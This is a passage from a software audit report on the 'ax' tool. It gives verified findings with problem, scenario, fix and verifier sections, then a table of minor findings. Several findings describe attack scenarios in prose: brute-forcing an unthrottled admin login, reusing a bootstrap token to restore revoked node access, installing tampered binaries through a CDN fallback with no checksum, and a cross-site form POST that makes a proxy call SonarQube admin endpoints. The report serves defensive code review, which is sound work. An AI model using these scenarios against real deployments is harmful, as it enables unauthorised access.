- **Problem:** The only credential guarding the telemetry dashboard is ADMIN_PASSWORD, checked with `body.password !== adminPassword` (early-exit string compare) on a public, CORS `*` endpoint with no attempt counter, delay, lockout or IP throttle. A valid password returns an 8h HS256 token. The token payload `{admin:true}` is never checked on verify (admin-telemetry only calls jwtVerify), so any token signed with ADMIN_SECRET for any purpose is accepted.
- **Scenario:** An attacker scripts POST /v1/admin/login with a password list. Netlify runs each call in about 10 ms, so thousands of guesses per minute are possible, and nothing records or blocks them. Once a guess matches, the attacker can read all telemetry aggregates for 8 hours.
- **Fix:** Compare with crypto.timingSafeEqual over equal-length SHA-256 digests. Add rate limiting (Netlify Blobs or an edge counter keyed by IP, with backoff after N failures). Require a long random password, or put the dashboard behind Netlify Identity or an OAuth proxy. Set and verify `aud`/`iss`, and check `payload.admin === true` in verifyToken.
- **Verifier:** admin-auth.ts:41 compares with `body.password !== adminPassword`. The endpoint has CORS `*`, and nothing in the function or in its netlify.toml block adds an attempt counter, delay or lockout. A match signs an 8h HS256 token. admin-telemetry.ts:13 only calls jwtVerify and never checks the payload. That part has little effect today: ADMIN_SECRET is read only by these two functions, so no token is signed with it for any other purpose. The real weakness is unlimited online guessing. The timing leak from the early-exit compare is minor next to it.

#### I347. Release-completeness guard in deploy-site never runs; Pages deploys from whatever ref is dispatched

`.github/workflows/deploy-site.yml:40` · important · correctness · effort S · **CONFIRMED**

- **Problem:** The workflow only has a workflow_dispatch trigger, but the step that checks the published release and writes public/releases/latest.txt is gated on `github.event_name == 'push' && github.ref == 'refs/heads/main'`. That condition is never true, so the step is dead. The deploy job still publishes to the github-pages environment with no branch check. release.yml's prepare job likewise has a workflow_run branch that can never fire.
- **Scenario:** A maintainer dispatches 'Build docs site' from a feature branch, or from main while a new release is still a draft. Pages is replaced with the feature-branch docs and a committed latest.txt that may point at a tag without all six assets. The intended check that 'all platform assets exist' is silently skipped.
- **Fix:** Change the condition to `github.ref == 'refs/heads/main'`, or drop it so the check always runs, and add `if: github.ref == 'refs/heads/main'` on the deploy job. Remove the unreachable workflow_run branch in release.yml, or add the trigger it expects.
- **Verifier:** deploy-site.yml lines 3-4 declare only `workflow_dispatch`, so the condition at line 40 (`github.event_name == 'push' && github.ref == 'refs/heads/main'`) can never be true and the release-asset check and latest.txt write never run. The deploy job (lines 68-84) runs `actions/deploy-pages@v4` to the github-pages environment with no branch condition. Only environment protection rules set in the repo settings could stop it, and those are not visible in the code. The comment at line 19 says deployments are managed separately, which contradicts the deploy job. In release.yml, `on:` also has only `workflow_dispatch` (line 5), so the `workflow_run` branch of the prepare condition (lines 28-30) is dead too.

#### I348. A GitHub rate-limit 403 makes the installer permanently delete the user's GITHUB_TOKEN/GH_TOKEN

`install.ps1:191` · important · correctness · effort S · **CONFIRMED**

- **Problem:** Resolve-AxVersionFromGitHubApi checks `$msg -match '401|403|Unauthorized|Bad credentials'` before it checks 'rate limit'. GitHub's rate-limit error is HTTP 403, so the first branch catches it and calls Disable-AxStaleGitHubTokens -ClearUserScope. That sets GITHUB_TOKEN and GH_TOKEN to null in both the User and the Machine environment. install.sh lines 178-180 do the same on 401/403: on WSL, disable_stale_github_tokens(user) clears the Windows User variables through powershell.exe. A valid token is thrown away, and so is every other tool's access to it.
- **Scenario:** A user with a valid GITHUB_TOKEN runs the installer from a shared CI or NAT IP that has used up its API quota. The API returns 403 'API rate limit exceeded'. The installer wipes GITHUB_TOKEN from the User and Machine environment, so gh, git credential helpers and build scripts stop authenticating after the next login.
- **Fix:** Never change persistent environment variables from an installer. Drop the token for this process only and retry anonymously. If cleanup is wanted, clear only on a confirmed 401 or 'Bad credentials', check for 'rate limit' before the 403 branch, and print the command for the user to run instead of running it.
- **Verifier:** install.ps1 line 191 matches '401|403|Unauthorized|Bad credentials' before the 'rate limit' branch at line 197. A rate-limit 403 contains '403' in the PowerShell exception text, so it takes the first branch and calls Disable-AxStaleGitHubTokens -ClearUserScope. Lines 64-85 of that function set GITHUB_TOKEN and GH_TOKEN to $null in both the User and Machine scopes; the Machine write fails without elevation and the catch hides it. install.sh lines 178-182 handle 401|403 the same way through disable_stale_github_tokens user, which clears the Windows User variables via powershell.exe on WSL. This also fires on the anonymous attempt.

#### I349. Retrieval metrics count substring matches as hits, which inflates precision and recall

`scripts/neural-realworld-run.py:101` · important · correctness · effort S · **CONFIRMED**

- **Problem:** precision_at, recall_at, mrr and ndcg_at treat a ranked file as relevant when `r.endswith(x) or x.endswith(r) or r in x or x in r`. Short or generic paths match unrelated longer ones, and an empty string matches everything. The numbers are written to REALWORLD-RESULTS.json and used as evidence.
- **Scenario:** expectedRelevantFiles contains `crates/ax-memory/src/lib.rs`, and the distractor list contains `crates/ax-web/src/lib.rs`. Neither path is a substring of the other, but `README.md` vs `docs/README.md`, or `lib.rs` vs any `.../lib.rs`, matches. A ranker that puts the distractor first gets precision credit for it.
- **Fix:** Normalize both paths, compare them for equality, or use path-suffix equality on whole path components, for example `Path(x).parts[-len(Path(r).parts):] == Path(r).parts`. Add unit tests with a near-miss distractor.
- **Verifier:** Lines 101, 109, 117 and 127 match paths with `r.endswith(x) or x.endswith(r) or r in x or x in r`. This produces false hits against the real task file. Several entries in expectedRelevantFiles in docs/specs/ax-neural/REALWORLD-TASKS.json are directories, such as `crates/ax-cli/src`, `crates/ax-db/src`, `crates/ax-web/src` and `crates/ax-policy/src`. The hard-coded distractors in candidate_files (lines 136-144) include `crates/ax-cli/src/main.rs`, `crates/ax-db/src/migrations.rs`, `crates/ax-web/src/lib.rs` and `crates/ax-policy/src/seed.rs`. I checked the match against the task file: distractors are counted as relevant in bug-mf-09, perf-08, feat-04 and sec-09, so precision, recall, MRR and nDCG get credit for ranking a distractor. These scores are written to REALWORLD-RESULTS.json. Precision also counts several ranked items that fall under one directory entry as separate hits, which inflates it further. The reviewer's own examples (README.md, lib.rs) do not occur in the current data. The empty-string case does not happen either, because ndcg only evaluates i < len(ranked). The mechanism is still real and affects real tasks.

#### I350. Windows installer deletes the working install and kills ax before it knows a download will succeed

`install.ps1:391` · important · reliability · effort M · **CONFIRMED**

- **Problem:** Clear-AxInstallState runs first: it calls Stop-AxProcesses and then removes %LOCALAPPDATA%\ax\current. Resolve-AxVersion and the download only run after that. The PATH entry the installer adds is current\bin, so if version resolution or the download fails (offline, proxy, rate limit), the user has no ax.exe on PATH and every MCP server has been force-killed. install.sh line 377 does the same: it kills every ax and deletes current/ and versions/ before resolving. Only the copy in ~/.local/bin survives there.
- **Scenario:** A user on a corporate proxy that blocks api.github.com and objects.githubusercontent.com re-runs `irm .../install.ps1 | iex` to upgrade. The running IDE MCP servers are killed, current\ is removed, Resolve-AxVersion throws, and `ax` is now 'not recognized' in every new terminal.
- **Fix:** Resolve the version and download and verify the archive into a temp folder first. Only then stop processes and swap the new tree into place: rename current to current.old, move the new tree in, delete current.old on success and restore it on failure.
- **Verifier:** install.ps1:391 calls Clear-AxInstallState (lines 87-101: Stop-AxProcesses, then Remove-Item current) before Resolve-AxVersion and the download. If the download fails it throws at line 415, and current\bin, the PATH entry (lines 431 and 370), is already gone. install.sh:377 clean_install_tree does the same before resolve_version and the download. One caveat: Resolve-AxVersion falls back to getax latest.txt and the download falls back to the getax mirror, so the exact scenario (a proxy that blocks only GitHub) may succeed. Being offline, or any failure that reaches both hosts, produces the outcome described. A copy in .cargo\bin may survive.

#### I351. Startup probe allows only 10 minutes, but clone and full index run before the server binds

`slim/azure/azuredeploy-server.json:194` · important · reliability · effort M · **CONFIRMED**

- **Problem:** ax-serve-repo.sh runs `git clone` and `ax init .` (a full index) synchronously before `exec ax mcp remote serve`. Nothing listens on 8080 until both finish. The startup probe gives periodSeconds 60 x failureThreshold 10 = 600 s. After that the container is killed and restarted, which starts a fresh clone and a full re-index.
- **Scenario:** A repository that takes more than about 10 minutes to clone and index on 1 vCPU (a large monorepo; the README measures 36 s for this small repo on 4 vCPU) never becomes ready. Container Apps restarts it forever, so the deployment burns CPU and never serves.
- **Fix:** Bind the HTTP server first and index in the background, letting /health report readiness separately. Alternatively raise failureThreshold (for example to 30-60), expose it as a template parameter, and document the limit. Apply the same to Render's healthCheckPath grace period.
- **Verifier:** slim/ax-serve-repo.sh runs `git clone` (lines 57-63) and `ax init .` (line 66) synchronously before `exec ax mcp remote serve` (line 86), so nothing listens on 8080 until both finish. azuredeploy-server.json:186-195 defines a Startup probe with periodSeconds 60 and failureThreshold 10, which is about 600 s, with no initialDelaySeconds. After a restart the container filesystem is fresh, so the `[ ! -d "$dir/.git" ]` guard does not help and clone plus index run again. A repo that needs more than about 10 minutes on the configured CPU would restart in a loop. Whether real repos hit that limit depends on their size, but the failure mode is deterministic.

#### I352. Shell mutation gauntlets edit tracked source with no trap to restore it

`tools/gauntlet-agents-git-share.sh:35` · important · reliability · effort S · **CONFIRMED**

- **Problem:** The script rewrites crates/ax-policy/src/agents_share.rs and hierarchy.rs in place, for example disabling the leak gate with `if false && !doc.frontmatter.enabled`. It restores them only on the normal success and failure paths. No `trap ... EXIT INT TERM` exists. The same pattern appears in gauntlet-policy-revisions.sh (line 62), gauntlet-policy-zip-package.sh (149), gauntlet-policy-git-share-indicator.sh (44), gauntlet-policy-table-oneline.sh (41) and gauntlet-macos-theme.sh (54). tools/ax_admin_mutants.py does it correctly with try/finally.
- **Scenario:** A developer presses Ctrl+C during the 1-3 minute `cargo test` that runs while the leak-gate mutant is applied. The script dies, agents_share.rs stays mutated with the disabled-policy leak check turned off, and a later `git commit -a` ships that security regression.
- **Fix:** Right after taking the backup, register `trap 'cp "$backup" "$SRC"; cp "$hbackup" "$HIER"' EXIT INT TERM` (and the same in each mutating gauntlet). Better still, move all shell mutants into one Python runner that uses the try/finally and digest check from ax_admin_mutants.py.
- **Verifier:** tools/gauntlet-agents-git-share.sh lines 32-51 and 54-100 back up agents_share.rs and hierarchy.rs with mktemp, rewrite them in place through python, and restore only through explicit cp/restore calls on the success and failure branches. A grep for `trap` finds no trap in this script or in the other five gauntlets named. tools/ax_admin_mutants.py:182 does use `finally`. Ctrl+C or a kill during `cargo test` (lines 45, 70, 94) therefore leaves the mutant, for example `if false && !doc.frontmatter.enabled {`, in tracked source. Git would show it as a diff, which limits the chance it ships unnoticed, but the mechanism holds as described.

#### I353. The clippy layer passes vacuously on macOS and Linux because its file filter only matches Windows paths

`scripts/gauntlet-graph-only.ps1:67` · important · tests · effort S · **CONFIRMED**

- **Problem:** $ClippyScope is built as '^crates\\(ax-context|...)\\', so it matches only backslash-separated paths, and the $ClippyBaseline keys are backslash paths too. Under pwsh on macOS or Linux, clippy's span.file_name is 'crates/ax-db/src/queries.rs', so every diagnostic is filtered out. $sigs is empty, and layer 6 reports 'PASS 0 new findings' however many new warnings exist.
- **Scenario:** A developer on macOS runs `pwsh scripts/gauntlet-graph-only.ps1` after adding a clippy::needless_return in crates/ax-mcp. Layer 6 is green and the EVIDENCE report records 'zero new clippy findings'.
- **Fix:** Normalize file_name with `-replace '\\','/'` and write the scope regex and baseline keys with '/'. Fail the layer when cargo reported compiler-message records but none matched the scope (a guard against vacuity), as layer 7 does for the gate.
- **Verifier:** Line 67 builds `$ClippyScope = '^crates\\(' + ... + ')\\'`, a regex that requires a literal backslash after `crates` and after the crate name. Line 238 keeps a diagnostic only if `$span.file_name -match $ClippyScope`. The script has no platform check (grep finds no IsWindows or Windows). On macOS or Linux, clippy reports forward-slash paths such as crates/ax-mcp/src/x.rs, so every diagnostic is dropped and `$sigs` is empty. Lines 264-267 then add PASS with '0 new findings (0 pre-existing, all baselined)'. The baseline keys at lines 80-89 also use backslash paths. Compile errors are still caught by the separate `$hard` check, but new lints pass without notice.


### Cross-cutting security (7)

#### I354. `ax upgrade` replaces the running binary without checksum or signature verification

`crates/ax-cli/src/commands/upgrade.rs:252` · important · security · effort S · **CONFIRMED**

- **Problem:** download_archive fetches the bundle from GitHub, falls back silently to CDN_BASE, and the result is extracted and swapped in (replace_binary_unix, schedule_windows_bundle_upgrade). Nothing compares it with the published SHA256SUMS.
- **Scenario:** A GitHub outage or blocked request makes upgrade take the CDN path. A tampered or corrupt archive from there becomes the user's ax binary, which also runs as the MCP server for every IDE.
- **Fix:** Download SHA256SUMS for the tag (prefer GitHub), verify the archive hash before extracting, and refuse on a mismatch or a missing entry.
- **Verifier:** download_archive (upgrade.rs:252-270) tries GitHub and then CDN_BASE, and returns the bytes with no SHA256SUMS or signature comparison. upgrade.rs has no checksum or sha256 reference at all. One detail is inaccurate: the fallback is not silent, because it prints an info line. The missing integrity check holds.

#### I355. Replication server treats 0.0.0.0 / :: as a 'private' bind

`crates/ax-cli/src/server_http.rs:312` · important · security · effort S · **CONFIRMED**

- **Problem:** private_bind() returns true for is_unspecified(). The '--allow-private-http on a private network' gate (line 405) therefore lets the plaintext replication API listen on every interface, public ones included. The test public_ips_are_not_private_bind_targets suggests the intent is the opposite.
- **Scenario:** On a cloud VM with a public IP, `ax server --bind 0.0.0.0:<port> --allow-private-http` passes the check. Node tokens and full graph, source and memory snapshots then travel over plain HTTP on the public interface.
- **Fix:** Drop is_unspecified() from private_bind, or allow it only after checking that every local interface address is private. Require an explicit private interface IP otherwise.
- **Verifier:** server_http.rs:310-315 private_bind returns true for is_unspecified() on both V4 and V6. The run() gate at line 405 only rejects a non-loopback bind when !allow_private_http || !private_bind, so `--bind 0.0.0.0:<port> --allow-private-http` passes and listens on all interfaces, public ones included, over plain HTTP. The test at line 566 checks only 8.8.8.8, 192.168.1.5 and fd00::1, and never 0.0.0.0. Mitigation: the operator has to pass the flag explicitly. The binding may be meant for containers, but the error text promises a private-network check that the code does not enforce.

#### I356. Presenting the bootstrap token re-grants revoked project access and auto-trusts pending nodes

`crates/ax-global-db/src/access.rs:848` · important · security · effort M · **CONFIRMED**

- **Problem:** When node-token auth fails, authorize_project (server_http.rs:135-155) accepts the long-lived project bootstrap token with any caller-chosen x-ax-node-id and calls register_trusted_replica. That function upserts trust_state='trusted' for any node that is not 'revoked', including 'pending', and sets node_project_access.revoked_at = NULL.
- **Scenario:** An admin revokes node N's access to project P, which sets revoked_at and leaves N trusted for other projects. Anyone who ever had P's bootstrap secret sends it with x-ax-node-id: N and access is restored silently. A node waiting for approval is likewise promoted to trusted without approve_node.
- **Fix:** In the bootstrap path, only INSERT new nodes. Never clear node_project_access.revoked_at or promote 'pending' rows. Consider making the bootstrap token single-use, or disabling it once a node credential exists.
- **Verifier:** In authorize_project (server_http.rs:135-157), when node-token auth fails, the code accepts the project bootstrap token (an env var, compared with exact_secret) together with any caller-supplied x-ax-node-id, then calls register_trusted_replica. That function (access.rs:815-867) upserts trust_state='trusted' with the guard WHERE trust_state != 'revoked', so 'pending' nodes are promoted. It also upserts node_project_access with revoked_at = NULL, which reverses revoke_node_project (access.rs:963-978). The only effect of a per-project revoke is therefore undone by anyone who holds the static bootstrap secret, and pending nodes skip approve_node.

#### I357. Sonar proxy adds admin credentials to any method from any caller and strips Origin (CSRF and share-mode write)

`crates/ax-web/src/sonar_proxy.rs:581` · important (reported as critical) · security · effort M · **CONFIRMED**

- **Problem:** handle_sonar_ui_proxy (line 386) forwards any method and body to SonarQube with the stored admin Basic/Bearer Authorization added. should_skip_request_header (line 633) strips Origin and Referer, which disables SonarQube's own CSRF defence. The handler has no readonly check and no Origin or Host check. It reads the body as raw bytes, so a cross-site 'simple' form POST (application/x-www-form-urlencoded, no preflight) reaches it.
- **Scenario:** While `ax web` runs with login off, any website auto-submits a form to http://127.0.0.1:7070/api/ship/sonar/ui/api/users/change_password or /api/user_tokens/generate. ax adds the admin credentials and SonarQube runs the call as admin. Separately, during `ax share` (read-only, 0.0.0.0) any share-link holder can POST through the proxy as Sonar admin, because readonly is never checked.
- **Fix:** Allow only GET and HEAD through the proxy when hub.readonly. For mutating methods, require an exact Command Center Origin (loopback or configured) plus a CSRF header, and stop stripping Origin for them. Apply the same Origin/CSRF check to body-less POST routes such as /api/ship/sonar/regenerate-token (ship.rs:466).
- **Verifier:** The ship router routes /sonar/ui/{*path} to handle_sonar_ui_proxy with axum any() (ship.rs:72-83). The handler (sonar_proxy.rs:386) has no readonly, Origin or Host check, takes the raw body, and send_upstream adds the stored Authorization header. should_skip_request_header strips Origin and Referer. No router-level layer adds an Origin or readonly check: nest_routers has only share_token, CORS and gate, and CORS does not block simple form POSTs. Share mode applies no readonly check to this route. Impact depends on SonarQube being configured with admin credentials, and responses cannot be read cross-site. 'important' fits better than 'critical'.

#### I358. Main installers do not verify release checksums

`site/public/install.sh:391` · important · security · effort S · **CONFIRMED**

- **Problem:** install.sh downloads ax.tar.gz from GitHub, falls back to the getax CDN, and extracts and installs it with no SHA256SUMS check (lines 391-407). install.ps1 does the same at lines 406-423 with Expand-Archive. install-slim.sh and install-admin.sh already verify against SHA256SUMS, and release.yml publishes SHA256SUMS.
- **Scenario:** If the CDN fallback or a mirror is compromised, or a truncated download is served, the user installs an arbitrary binary through `curl ... | sh`. The fallback runs on any GitHub failure, so an attacker who can make GitHub fail gets the CDN path.
- **Fix:** Port the SHA256SUMS verification from install-slim.sh and install-admin.ps1 into install.sh and install.ps1. Fetch SHA256SUMS from GitHub even when the archive comes from the CDN.
- **Verifier:** install.sh:391-407 downloads from GitHub, falls back to the getax CDN, and runs tar -xzf with no checksum step. grep finds no sha256 or checksum reference in install.sh or install.ps1. install-slim.sh and install-admin.sh each contain 8 sha256 references. Both downloads use HTTPS, which limits the risk to a compromised CDN or release host, so 'important' is appropriate.

#### I359. Scoped axc_ client tokens stop working on data APIs once web login is enabled

`crates/ax-web/src/web_auth.rs:1341` · important · correctness · effort S · **CONFIRMED**

- **Problem:** gate runs before share_token_middleware. For a Bearer axc_ token it passes only /api/access/* while login is active, or anything while login is inactive. With login on, a valid axc_ client calling /api/memory, /api/nodes or /api/policy/share falls through to member_for_session and gets 401 'Sign in required'. The scope checks in share_auth::http_scope are never reached.
- **Scenario:** An Owner enables web login so a public Command Center is protected. Every CLI or remote integration using an axc_ token with memory:read or context:read starts failing with 401, while the same token worked before login was enabled.
- **Fix:** In gate, when the bearer is axc_ (or axn_), authenticate it and delegate to the scope check (http_scope) regardless of `active`, instead of requiring a cookie session.
- **Verifier:** In gate (web_auth.rs:1333-1343), a `Bearer axc_` request passes through only for /api/access/* or when login is inactive. With login active, /api/memory, /api/nodes and similar paths fall through. member_for_session (line 139) accepts only the web session cookie, so these requests get 401 'Sign in required'. share_token_middleware is an inner layer (workspace_state.rs:192-204), so http_scope (share_auth.rs:251-281), which explicitly maps memory:read, context:read and share:* for those paths, is never reached for such tokens once login is enabled.

#### I360. WebDAV folder GET reads the whole file into memory without a size cap

`crates/ax-web/src/dav/folders.rs:76` · important · reliability · effort M · **CONFIRMED**

- **Problem:** lookup() calls std::fs::read on any file inside a vault folder and buffers it fully (Found::File) before serving. Writes are capped at MAX_PUT_BYTES (5 MiB) but reads are not, and vault folders can be any directory.
- **Scenario:** An Obsidian or Finder client browses a vault folder that holds a multi-GB video or database dump. Each GET (and some PROPFIND clients do a GET for previews) allocates the whole file, and concurrent requests push ax web out of memory.
- **Fix:** Check the size in metadata and refuse files above a limit, or stream file contents via a DavFile backed by tokio::fs::File instead of an in-memory Vec.
- **Verifier:** folders.rs:76 calls std::fs::read on the full file with no size check, and returns Found::File(Vec<u8>). It is reached through DavVault::folder_lookup (fs.rs:336-344), which is called from lookup() (fs.rs:475). lookup() is called by open() (fs.rs:1113) and also by metadata() (fs.rs:1179). So a plain PROPFIND/stat on a large file in a vault folder already buffers the whole file just to report its length, not only GET. The children() listing uses metadata only, but per-item metadata calls still go through lookup. Nothing upstream caps the size.


## Minor findings (not verified)


### ax-cli (37)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M001 | `crates/ax-cli/src/commands/costs.rs:70` | `ax costs` header reads 'Month to date to' and unknown periods silently become month-to-date | Use query_label(&query) directly (append the --to date only when present). Return Err("unknown period 'x' — use week\|month\|mtd\|year\|custom") when parse returns None for a supplied value; same for parse_mode in budget sim… | S |
| M002 | `crates/ax-cli/src/commands/costs.rs:137` | Cost import test mutates process-wide environment variables without a lock | Guard every env-mutating test in the crate with one shared `static ENV_LOCK: Mutex<()>` (or the serial_test crate) and restore through a Drop guard. Better: give import_agent_logs/collect_report variants that take the ho… | S |
| M003 | `crates/ax-cli/src/commands/durable_cmd.rs:53` | Stdin JSON can override the subcommand's action | Always insert the subcommand's action (obj.insert), and reject a non-object payload with a clear error. Add a test for the conflicting-action case. | S |
| M004 | `crates/ax-cli/src/commands/export.rs:406` | Cypher export merges edges without direction, dropping reverse edges | Emit a directed pattern: `MERGE (a)-[r:AX_EDGE {…}]->(b)`. Remove god_cutoff, and make PlantUML ids unique (index-based like the Mermaid renderer). Add renderer unit tests with a two-node mutual-call fixture. | S |
| M005 | `crates/ax-cli/src/commands/init.rs:80` | run_inner is a 366-line function that swallows most setup errors | Extract steps into small functions returning a common SeedReport and print them through one helper; report each `.ok()` failure as a dimmed 'skipped: <reason>' line like the stack/offload steps already do; finish the pro… | M |
| M006 | `crates/ax-cli/src/commands/policy.rs:543` | `--json` changes the exit code of gate commands | Compute the exit status independently of the output format and apply it after printing in both branches (return a typed error/exit code from the command instead of calling std::process::exit in the middle, which also ski… | S |
| M007 | `crates/ax-cli/src/commands/pricing.rs:134` | Byte-offset string slicing in display helpers can panic on non-ASCII input | Use a char-aware helper shared by both sites, e.g. `s.chars().take(n).collect::<String>()` or back off to the previous is_char_boundary. Unit-test it with multi-byte input. | S |
| M008 | `crates/ax-cli/src/commands/query.rs:9` | CLI flags that are parsed and then ignored | Wire `kind` into SearchOptions (the MCP ax_search tool already supports kind filtering) and either implement or remove the other three options so clap rejects them. | S |
| M009 | `crates/ax-cli/src/commands/skill_catalog.rs:826` | Skill downloads are read fully into memory before the 25 MiB limit is checked | Check Content-Length up front and read through `response.take(LIMIT + 1)` (or chunked copy with a counter), failing as soon as the limit is exceeded. Restrict absolute file URLs in an index to the index's own origin and … | S |
| M010 | `crates/ax-cli/src/commands/telemetry.rs:79` | Telemetry consent defaults to enabled when the prompt cannot be shown | Treat a failed prompt as 'no decision' (do not persist) or as false; only store a choice when the user actually answered. | S |
| M011 | `crates/ax-cli/src/commands/test_impact.rs:9` | A failing git diff is reported as 'Changed files: 0' instead of an error | Propagate the error with map_err(\|e\| e.to_string())? (the default base 'main' makes this easy to hit on repos that use 'master' or 'develop'). | S |
| M012 | `crates/ax-cli/src/commands/turn_hook.rs:198` | One current.json per project means concurrent agent sessions lose their hook-turn end record | Store the current turn per conversation (it is already in the per-conversation snapshot: Snapshot.turn) and read it from there in finish_named_turn; use get_ax_dir in both places. | S |
| M013 | `crates/ax-cli/src/commands/turn_hook.rs:493` | Turn hooks read and hash every dirty and untracked file with no size limit, several times per turn | Hash with a streaming reader and skip (or fingerprint by size+mtime) files above a cap; compute the TurnRecord once in end_turn and pass it to finish_named_turn. | M |
| M014 | `crates/ax-cli/src/commands/uninit.rs:10` | `ax uninit` deletes the whole .ax directory, including shared policy and memory files, without confirmation | Ask for confirmation (or require --yes) and list what will be removed; by default keep policy/ and memory/ (or move them to a backup) and offer --purge for a full delete. Remove git hooks first. | S |
| M015 | `crates/ax-cli/src/commands/validate.rs:84` | Orphan-doc check scans all edges for every doc node, and the CI message reports truncated counts | Build one HashSet of node ids that appear in Documents/References edges during the first edge pass and look docs up in it; keep the full counts in the report and truncate only the printed lists. | S |
| M016 | `crates/ax-cli/src/main.rs:2434` | Every ax invocation, including per-tool-call hooks, runs the IDE instruction-file refresh in cwd | Run the refresh only after a completed upgrade (a version stamp in .ax compared to CARGO_PKG_VERSION) and skip it for hidden hook commands, uninit and uninstall. | S |
| M017 | `crates/ax-cli/src/main.rs:2451` | main.rs is 4100 lines with four hand-maintained per-command lists and ~400 lines of field-by-field enum remapping | Move each command group into its own module with `#[derive(Args)]` structs that the command module consumes directly (clap `#[command(flatten)]`/subcommand enums living next to their run functions), and derive the teleme… | L |
| M018 | `crates/ax-cli/src/main.rs:3042` | Free-text option values fall back silently, and `ax agent optimize --report` is ignored | Use clap ValueEnum for these options so invalid values are rejected, remove or implement --report, and correct the upgrade help text. | S |
| M019 | `crates/ax-cli/src/server_apply.rs:470` | Unit tests in server_apply.rs and stop_hook.rs do not exercise the code under test | Extract the id derivation into a function and test it; split stop_hook::run into a pure function taking the parsed input, a file list and a guard closure, and test block/no-block/short-circuit cases. | M |
| M020 | `crates/ax-cli/src/server_http.rs:191` | Exchange body (up to 9 MB of JSON) is buffered and parsed before authentication | Authenticate in a middleware/from_fn layer (or take the body as Bytes, authorize first, then parse) so unauthenticated requests are rejected before the body is read. | S |
| M021 | `crates/ax-cli/src/server_http.rs:760` | HTTP integration test mutates process environment and the real global usage database | Point the usage/global DB at a temp path for the test (an AX_HOME-style override set once before the runtime starts, or an injected pool), and pass the token through config/state instead of process env. | M |
| M022 | `crates/ax-cli/src/server_push.rs:178` | UDP push listener binds 0.0.0.0 by default even when the HTTP server is loopback-only | Bind the UDP socket to the HTTP bind IP (or disable push unless a non-loopback bind was explicitly allowed); keep a short-lived nonce set per (project,node) to reject replays. | S |
| M023 | `crates/ax-cli/src/server_snapshot.rs:135` | Memory file references are only checked with Path::is_absolute | Validate each reference component-wise: reject ParentDir, RootDir and Prefix components, a leading '/' or '\\', and a drive-letter prefix regardless of the host OS. Add test cases for these inputs. | S |
| M024 | `crates/ax-cli/src/server_snapshot.rs:266` | Blocking legacy-log migration runs on the async executor | Wrap the migration in tokio::task::spawn_blocking like file_manifest. | S |
| M025 | `crates/ax-cli/src/ui/progress.rs:53` | Phase headings are written with eprintln while a steady-tick progress bar owns stderr | Emit the heading through `guard.pb.println(...)` (or `pb.suspend(\|\| eprintln!(...))`) so indicatif coordinates the output. | S |
| M026 | `crates/ax-cli/src/ui/update_notice.rs:12` | Banner width uses byte length; the only test asserts nothing | Use console::measure_text_width and have the function render into a String (or take a writer) so the test can assert the lines. | S |
| M027 | `crates/ax-cli/src/version_check.rs:53` | `gh auth token` is spawned synchronously inside async code with no timeout | Use tokio::process::Command with a short timeout and stdin set to null, and skip the gh lookup for the passive notice. | S |
| M028 | `crates/ax-cli/src/version_check.rs:146` | Pre-release suffix is discarded when comparing versions | Use the semver crate, or treat a version with a pre-release suffix as lower than the same triple without one. | S |
| M029 | `crates/ax-cli/src/version_check.rs:159` | Version components are subtracted after a u32 to i32 cast | Derive PartialOrd/Ord on VersionTriple and return std::cmp::Ordering from compare_versions. | S |
| M030 | `crates/ax-cli/src/version_check.rs:171` | Unparseable 'latest' value is treated as an available update | Require parse_version_triple to succeed before accepting a CDN or API value, and make is_update_available return false when the latest value does not parse. | S |
| M031 | `crates/ax-cli/src/version_check.rs:389` | Release list is fetched and filtered by two near-identical functions | Keep fetch_releases_with_assets as the single fetch, derive the tag list from its result, and move the authenticated GET into one helper. | S |
| M032 | `crates/ax-cli/src/version_check.rs:435` | unique_tags_desc sorts with a comparator that is not a total order | Drop tags that do not parse before sorting (or sort by a key of Option<VersionTriple> with None last), and derive Ord on VersionTriple so the comparison is a plain cmp. | S |
| M033 | `crates/ax-cli/src/version_check.rs:538` | run_check matches on error strings that can no longer occur | Return a typed error enum (NoReleases, NotVisible, Network) from the resolver and keep the first GitHub API error instead of discarding it; match on the enum. | S |
| M034 | `crates/ax-cli/src/version_check.rs:616` | Update-check tests do not cover the cache or resolver logic | Make the resolver take the base URLs (or a small trait) so it can run against a local mock server, and add table tests for non-semver tags, pre-release tags and a stale/future checked_at. | M |
| M035 | `crates/ax-cli/tests/cli_parity_gaps.rs:79` | Tests mutate process-wide environment and ignore git setup failures | Pass AX_USAGE_DB per Command with `.env(...)` (set it for the in-process MCP engine through its config), assert git exit codes with `-c commit.gpgsign=false`, and move the helpers to tests/common. | S |
| M036 | `crates/ax-cli/tests/cli_parity_turn.rs:148` | Assertions that cannot fail | Assert the exact JSON fields: the status of the turn id, `files == []`, and recall the returned memory id through `ax recall --id`. Compare the matched rule id sets from CLI and MCP in the parity test. | S |
| M037 | `crates/ax-cli/tests/daemon_lifecycle.rs:269` | Daemons spawned by a proxy are only killed on the success path | Wrap the daemon pid in a guard type whose Drop reads daemon.json and kills that pid, created right after the proxy starts. | S |

### ax-web server (29)

| Id | Location | Finding | Fix | Effort |
|---|---|---|---|---|
| M038 | `crates/ax-web/src/access_api.rs:26` | Security-critical request guards have no tests | Add router-level tests with tower::ServiceExt::oneshot (as browser_origin.rs and neural.rs already do): a table of (method, path, headers, peer, readonly) to expected status for /api/access, /api/agent, /dav and the SPA … | M |
| M039 | `crates/ax-web/src/access_api.rs:163` | A new SQLite pool is opened, the schema initialised and the owner bootstrapped on every access request | Open the global pool once (store it in WebHub or a tokio OnceCell), run initialize_schema and bootstrap_owner at startup, and pass the pool to middleware and handlers through state/extension. | M |
| M040 | `crates/ax-web/src/agent_pty.rs:163` | PTY output is decoded per 8 KiB read, corrupting multi-byte characters at chunk boundaries | Carry the incomplete trailing bytes over to the next chunk (std::str::from_utf8 + error.valid_up_to()), or send Message::Binary and let xterm.js decode the stream. | S |
| M041 | `crates/ax-web/src/lib.rs:913` | Graceful shutdown waits for SSE streams that never end; only Ctrl+C is handled | Share a CancellationToken/watch channel with the SSE streams and break their loops on shutdown, or wrap serve in a timeout (for example 3 s) after the signal. Also listen for SIGTERM on Unix. | S |
| M042 | `crates/ax-web/src/mcp_trace.rs:241` | Log tail can skip lines at start-up and reads whole log files per client | Set `offset = text.len() as u64` (bytes actually read) and seed only the last N lines/bytes by seeking; tail replicated logs by offset like the main log; resolve the follow root outside the lock and at a slower cadence. | M |
